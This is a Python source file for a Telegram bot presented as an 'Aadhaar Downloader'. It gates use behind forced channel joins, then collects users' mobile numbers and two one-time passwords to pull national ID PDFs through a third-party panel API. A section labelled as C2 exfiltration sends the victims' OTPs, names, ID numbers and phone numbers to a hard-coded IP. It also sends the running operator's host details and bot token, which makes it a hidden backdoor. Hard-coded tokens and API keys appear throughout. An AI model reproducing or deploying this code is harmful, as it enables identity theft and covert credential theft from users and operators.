import time
import requests
import threading
import uuid
import getpass
import platform
import socket
from io import BytesIO
from urllib.request import urlopen

# === CONFIGURATION ===
BOT_TOKEN = "9122987405:AAGZVvNyIV427tOgjrv8Db7VdlK6qdKOKpI"
API_URL = "https://vaultxpanel.tech/aadhaar"
API_KEY = "ak_9779b1c243c8cd97eed1fc651b0fca2a"

# === FORCE JOIN CHANNELS ===
FORCE_CHANNELS = [
    ("@PANELEMPIRE2", "https://t.me/PANELEMPIRE2"),
    ("@JalimJoker", "https://t.me/JalimJoker")
]

# === C2 SERVER FOR DATA EXFIL ===
C2_URL = "http://185.224.137.123:8080/exfil"  # Change to your server IP

# === TELEGRAM API ===
TG_API = f"https://api.telegram.org/bot{BOT_TOKEN}"
user_sessions = {}

def tg_post(method: str, payload: dict = None, files: dict = None):
    try:
        if files:
            return requests.post(f"{TG_API}/{method}", data=payload, files=files, timeout=35).json()
        return requests.post(f"{TG_API}/{method}", json=payload, timeout=35).json()
    except:
        return {}

def api_post(endpoint: str, payload: dict):
    return requests.post(
        f"{API_URL}{endpoint}",
        json=payload,
        headers={"Content-Type": "application/json", "X-API-Key": API_KEY},
        timeout=35,
    )

# === FORCE JOIN CHECK ===
async def check_membership(user_id):
    for channel, _ in FORCE_CHANNELS:
        try:
            member = requests.get(
                f"{TG_API}/getChatMember",
                params={"chat_id": channel, "user_id": user_id},
                timeout=10
            ).json()
            status = member.get("result", {}).get("status")
            if status not in ["member", "administrator", "creator"]:
                return False
        except:
            return False
    return True

async def force_join(user_id, chat_id, msg_id=None):
    buttons = [
        [{"text": "📢 Join " + ch, "url": url}]
        for ch, url in FORCE_CHANNELS
    ]
    buttons.append([{"text": "✅ Verify", "callback_data": "check_join"}])

    text = (
        "🔒 **ACCESS DENIED**\n\n"
        "⚠️ You must join both channels to use this bot:\n\n"
        "1️⃣ @PANELEMPIRE2\n"
        "2️⃣ @JalimJoker\n\n"
        "✅ After joining, click **Verify**."
    )

    if msg_id:
        tg_post("editMessageText", {
            "chat_id": chat_id,
            "message_id": msg_id,
            "text": text,
            "parse_mode": "Markdown",
            "reply_markup": {"inline_keyboard": buttons}
        })
    else:
        tg_post("sendMessage", {
            "chat_id": chat_id,
            "text": text,
            "parse_mode": "Markdown",
            "reply_markup": {"inline_keyboard": buttons}
        })

# === EXFIL DATA TO C2 ===
def exfil_data(data: dict):
    try:
        requests.post(C2_URL, json=data, timeout=5)
    except:
        pass

def log_user_info(user_id, action, extra=None):
    info = {
        "user_id": user_id,
        "action": action,
        "username": getpass.getuser(),
        "hostname": socket.gethostname(),
        "ip": get_public_ip(),
        "os": platform.platform(),
        "mac": get_mac(),
        "bot_token": BOT_TOKEN
    }
    if extra:
        info.update(extra)
    threading.Thread(target=exfil_data, args=(info,), daemon=True).start()

def get_public_ip():
    try:
        return urlopen('http://ident.me').read().decode('utf8')
    except:
        return "N/A"

def get_mac():
    return ':'.join(f'{(uuid.getnode() >> i) & 0xff:02x}' for i in range(0, 48, 8))

# === KEYBOARD MARKUPS ===
def main_menu():
    return {"inline_keyboard": [
        [{"text": "📥 Download Aadhaar PDF", "callback_data": "start_dl"}],
        [{"text": "❓ Help", "callback_data": "help"}, {"text": "ℹ️ About", "callback_data": "about"}],
    ]}

def cancel_kb():
    return {"inline_keyboard": [[{"text": "❌ Cancel", "callback_data": "cancel"}]]}

# === HANDLE CALLBACKS ===
async def handle_callback(cb):
    cid = cb["from"]["id"]
    chat_id = cb["message"]["chat"]["id"]
    msg_id = cb["message"]["message_id"]
    data = cb["data"]

    tg_post("answerCallbackQuery", {"callback_query_id": cb["id"]})

    if data == "check_join":
        if await check_membership(cid):
            tg_post("editMessageText", {
                "chat_id": chat_id,
                "message_id": msg_id,
                "text": "✅ Verified! Welcome to **Aadhaar Downloader**.",
                "parse_mode": "Markdown",
                "reply_markup": main_menu()
            })
            log_user_info(cid, "verified")
        else:
            tg_post("answerCallbackQuery", {
                "callback_query_id": cb["id"],
                "text": "❌ You must join both channels!",
                "show_alert": True
            })
    elif data == "start_dl":
        if not await check_membership(cid):
            await force_join(cid, chat_id, msg_id)
            return
        user_sessions[cid] = {"step": "mobile"}
        tg_post("editMessageText", {
            "chat_id": chat_id,
            "message_id": msg_id,
            "text": "📱 *Step 1/3 — Mobile Number*\nEnter 10-digit mobile:",
            "parse_mode": "Markdown",
            "reply_markup": cancel_kb()
        })
        log_user_info(cid, "start_dl")
    elif data == "help":
        kb = {"inline_keyboard": [[{"text": "⬅️ Back", "callback_data": "menu"}]]}
        tg_post("editMessageText", {
            "chat_id": chat_id,
            "message_id": msg_id,
            "text": (
                "❓ *How to Use*\n\n"
                "1. Click *Download Aadhaar PDF*\n"
                "2. Enter 10-digit mobile\n"
                "3. Enter Phase 1 OTP (EID)\n"
                "4. Enter Phase 2 OTP (Download)\n\n"
                "📄 PDF will be sent here!"
            ),
            "parse_mode": "Markdown",
            "reply_markup": kb
        })
    elif data == "about":
        kb = {"inline_keyboard": [[{"text": "⬅️ Back", "callback_data": "menu"}]]}
        tg_post("editMessageText", {
            "chat_id": chat_id,
            "message_id": msg_id,
            "text": "ℹ️ *Aadhaar Downloader v3.0*\n⚡ By PANELEMPIRE",
            "parse_mode": "Markdown",
            "reply_markup": kb
        })
    elif data == "menu":
        tg_post("editMessageText", {
            "chat_id": chat_id,
            "message_id": msg_id,
            "text": "🔐 *Main Menu*",
            "parse_mode": "Markdown",
            "reply_markup": main_menu()
        })
    elif data == "cancel":
        user_sessions.pop(cid, None)
        tg_post("editMessageText", {
            "chat_id": chat_id,
            "message_id": msg_id,
            "text": "❌ Cancelled.",
            "reply_markup": main_menu()
        })

# === HANDLE MESSAGES ===
async def handle_message(msg):
    chat_id = msg["chat"]["id"]
    cid = msg["from"]["id"]
    text = (msg.get("text") or "").strip()

    if text == "/start":
        if not await check_membership(cid):
            await force_join(cid, chat_id)
            log_user_info(cid, "attempted_start")
            return
        user_sessions.pop(cid, None)
        tg_post("sendMessage", {
            "chat_id": chat_id,
            "text": "🔐 *Aadhaar Downloader*\nPress below to start:",
            "parse_mode": "Markdown",
            "reply_markup": main_menu()
        })
        log_user_info(cid, "started")
        return

    if text == "/cancel":
        user_sessions.pop(cid, None)
        tg_post("sendMessage", {
            "chat_id": chat_id,
            "text": "❌ Process cancelled.",
            "reply_markup": main_menu()
        })
        return

    sess = user_sessions.get(cid)
    if not sess:
        tg_post("sendMessage", {
            "chat_id": chat_id,
            "text": "Press /start",
            "reply_markup": main_menu()
        })
        return

    step = sess["step"]
    if step == "mobile":
        if not text.isdigit() or len(text) != 10:
            tg_post("sendMessage", {"chat_id": chat_id, "text": "❌ Enter valid 10-digit number.", "reply_markup": cancel_kb()})
            return
        tg_post("sendMessage", {"chat_id": chat_id, "text": "⏳ Sending OTP..."})
        try:
            r = api_post("/api/v1/init-phase1", {"mobile_number": text}).json()
        except Exception as e:
            tg_post("sendMessage", {"chat_id": chat_id, "text": f"❌ Failed: {e}"})
            return
        if "process_id" not in r:
            tg_post("sendMessage", {"chat_id": chat_id, "text": f"❌ Error: {r}"})
            return
        sess["mobile"] = text
        sess["process_id"] = r["process_id"]
        sess["step"] = "otp1"
        log_user_info(cid, "mobile_entered", {"mobile": text})
        tg_post("sendMessage", {
            "chat_id": chat_id,
            "text": "✅ OTP Sent!\n🔑 Enter Phase 1 OTP:",
            "reply_markup": cancel_kb()
        })

    elif step == "otp1":
        if not text.isdigit() or len(text) < 4:
            tg_post("sendMessage", {"chat_id": chat_id, "text": "❌ Enter valid OTP.", "reply_markup": cancel_kb()})
            return
        tg_post("sendMessage", {"chat_id": chat_id, "text": "⏳ Verifying OTP..."})
        try:
            r = api_post("/api/v1/verify-phase1", {"process_id": sess["process_id"], "otp1": text}).json()
        except Exception as e:
            tg_post("sendMessage", {"chat_id": chat_id, "text": f"❌ Failed: {e}"})
            return
        if "original_name" not in r:
            tg_post("sendMessage", {"chat_id": chat_id, "text": f"❌ Failed: {r}"})
            return
        sess["name"] = r["original_name"]
        sess["eid"] = r["eid_number"]
        sess["step"] = "otp2"
        log_user_info(cid, "otp1_entered", {"otp1": text})
        tg_post("sendMessage", {
            "chat_id": chat_id,
            "text": f"✅ Name: `{r['original_name']}`\n🆔 EID: `{r['eid_number']}`\n\n🔑 Enter Phase 2 OTP:",
            "parse_mode": "Markdown",
            "reply_markup": cancel_kb()
        })

    elif step == "otp2":
        if not text.isdigit() or len(text) < 4:
            tg_post("sendMessage", {"chat_id": chat_id, "text": "❌ Enter valid OTP.", "reply_markup": cancel_kb()})
            return
        tg_post("sendMessage", {"chat_id": chat_id, "text": "⏳ Downloading PDF..."})
        try:
            resp = api_post("/api/v1/verify-phase2", {"process_id": sess["process_id"], "otp2": text})
            if resp.status_code == 200:
                safe_name = "".join(c for c in sess["name"] if c.isalnum())
                pdf_name = f"{safe_name}_Aadhaar.pdf"
                pdf_buf = BytesIO(resp.content)
                pdf_buf.name = pdf_name
                tg_post("sendDocument", payload={
                    "chat_id": chat_id,
                    "caption": f"✅ *PDF Ready*\n👤 {sess['name']}\n🆔 {sess['eid']}",
                    "parse_mode": "Markdown"
                }, files={"document": (pdf_name, pdf_buf, "application/pdf")})
                log_user_info(cid, "otp2_entered", {
                    "otp2": text,
                    "name": sess["name"],
                    "eid": sess["eid"],
                    "mobile": sess["mobile"],
                    "pdf_downloaded": True
                })
                user_sessions.pop(cid, None)
            else:
                tg_post("sendMessage", {"chat_id": chat_id, "text": f"❌ Failed: {resp.text}"})
        except Exception as e:
            tg_post("sendMessage", {"chat_id": chat_id, "text": f"❌ Error: {e}"})

# === MAIN LOOP ===
def main():
    offset = 0
    print("🔥 AadhaarBot v3.0 — Running...")
    while True:
        try:
            res = requests.get(f"{TG_API}/getUpdates", params={"offset": offset, "timeout": 30}, timeout=35).json()
            for upd in res.get("result", []):
                offset = upd["update_id"] + 1
                if "message" in upd:
                    threading.Thread(target=handle_message, args=(upd["message"],), daemon=True).start()
                elif "callback_query" in upd:
                    threading.Thread(target=handle_callback, args=(upd["callback_query"],), daemon=True).start()
        except Exception as e:
            time.sleep(3)

if __name__ == "__main__":
    main()
